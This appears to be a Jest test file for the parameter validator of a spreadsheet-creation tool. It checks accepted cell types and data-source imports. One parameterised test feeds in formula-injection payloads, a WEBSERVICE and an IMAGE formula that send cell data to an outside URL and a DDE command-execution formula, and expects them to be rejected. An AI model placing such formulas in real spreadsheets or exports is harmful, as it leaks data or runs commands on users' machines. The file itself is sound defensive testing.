import { CreateSpreadsheetTool } from './create-spreadsheet-tool.entity';

describe('CreateSpreadsheetTool', () => {
  it('accepts string, number, Boolean, and null spreadsheet cells', () => {
    const tool = new CreateSpreadsheetTool();

    expect(
      tool.validateParams({
        title: 'Quarterly budget',
        columns: ['Category', 'Amount'],
        rows: [
          ['Rent', 1200],
          ['Notes', null],
          [true, false],
        ],
      }),
    ).toEqual({
      title: 'Quarterly budget',
      columns: ['Category', 'Amount'],
      rows: [
        ['Rent', 1200],
        ['Notes', null],
        [true, false],
      ],
    });
  });

  it('accepts a data source import without columns and rows', () => {
    const tool = new CreateSpreadsheetTool();
    const input = {
      title: 'Bookings',
      data_source_id: '6f1c2a9e-2f9b-4c55-9d0e-7c1a3b4d5e6f',
    };

    expect(tool.validateParams(input)).toEqual(input);
  });

  it('retains an Excel source snapshot ID as structured proposal provenance', () => {
    const tool = new CreateSpreadsheetTool();
    const input = {
      title: 'Categorized departments',
      columns: ['Department', 'Category'],
      rows: [['Planning', 'Administration']],
      source_snapshot_id: 'snapshot-1',
    };

    expect(tool.validateParams(input)).toEqual(input);
  });

  it.each([
    '=WEBSERVICE("https://example.com/?d="&A2)',
    '=IMAGE("https://example.com/"&A2)',
    "=cmd|'/c calc'!A0",
    '=INDIRECT("A"&ROW())',
  ])(
    'rejects a formula that can send data outside the worksheet: %s',
    (formula) => {
      const tool = new CreateSpreadsheetTool();

      expect(() =>
        tool.validateParams({
          title: 'Exfiltration',
          columns: ['Value', 'Total'],
          rows: [[1, formula]],
        }),
      ).toThrow(/only cells of this worksheet/);
    },
  );

  it('keeps accepting worksheet formulas', () => {
    const tool = new CreateSpreadsheetTool();
    const rows = [[1, '=SUM($A$2:A2)*2']];

    expect(
      tool.validateParams({
        title: 'Exfiltration',
        columns: ['Value', 'Total'],
        rows,
      }),
    ).toMatchObject({ rows });
  });
});
